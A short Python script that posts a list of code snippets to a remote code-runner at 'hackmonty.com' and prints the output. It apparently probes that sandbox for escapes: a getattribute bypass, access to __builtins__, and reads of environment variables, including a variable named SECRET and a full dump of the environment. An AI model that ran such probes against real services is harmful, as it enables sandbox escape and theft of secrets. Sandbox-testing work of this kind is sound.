import httpx, json, time
client = httpx.Client(timeout=15)

tests = [
    # type.__getattribute__ bypass
    ("type_getattr", "x = [1,2]\nprint(type.__getattribute__(x, '__class__'))"),
    
    # type.__getattribute__ on dict
    ("type_getattr_dict", "d = {'a': 1}\nprint(type.__getattribute__(d, '__class__'))"),
    
    # dict.__getitem__ on object (might work differently)
    ("dict_getitem", "d = {'__builtins__': None}\nprint(dict.get(d, '__builtins__', 'nf'))"),
    
    # F-strings with nested attr
    ("fstring", "x = [1,2]\nprint(f'{x}')"),
    
    # operator module
    ("operator", "import operator\nprint(dir(operator))"),
    
    # os.environ['SECRET'] - direct index
    ("environ_direct", "import os\ntry:\n print(os.environ['SECRET'])\nexcept KeyError:\n print('KeyError')\nexcept Exception as e:\n print(type(e).__name__,':',e)"),
    
    # os.environ.get - we already did this
    # Try another approach to env vars
    ("environ_get", "import os\ntry:\n for k,v in os.environ.items():\n  print(f'{k}={v}')\nexcept Exception as e:\n print(type(e).__name__,':',e)"),
    
    # Can we overwrite os.environ?
    ("environ_write", "import os\ntry:\n os.environ['NEW_KEY'] = 'value'\n print('write ok')\nexcept Exception as e:\n print(type(e).__name__,':',e)"),
    
    # What about Buffer objects?
    ("buffer", "b = b'test'\nbf = buffer(b)\nprint(type(bf))"),
    
    # Create slice and use it directly
    ("slice_call", "s = slice(None, None, -1)\ntry:\n print(s.indices(10))\nexcept Exception as e:\n print(type(e).__name__,':',e)"),
    
    # Try creating a Generator
    ("generator", "def g():\n return (x for x in [1,2])\nprint(g())"),
]

for label, code in tests:
    if not code.strip(): continue
    try:
        r = client.post("https://hackmonty.com/run/",
            headers={"content-type": "application/json"},
            json={"code": code}, timeout=15)
        body = r.json()
        po = body.get("print_output", "")
        err = body.get("error", "")
        kind = body.get("kind", "")
        print(f"=== {label} ===")
        if po and po.strip():
            for line in po.strip().split('\n'):
                print(f"  {line}")
        if err: print(f"  ERR: {err[:200]}")
        if kind not in ("completed", "runtime_error"):
            print(f"  KIND: {kind}")
    except Exception as e:
        print(f"  ERROR: {e}")
    time.sleep(1.5)

client.close()
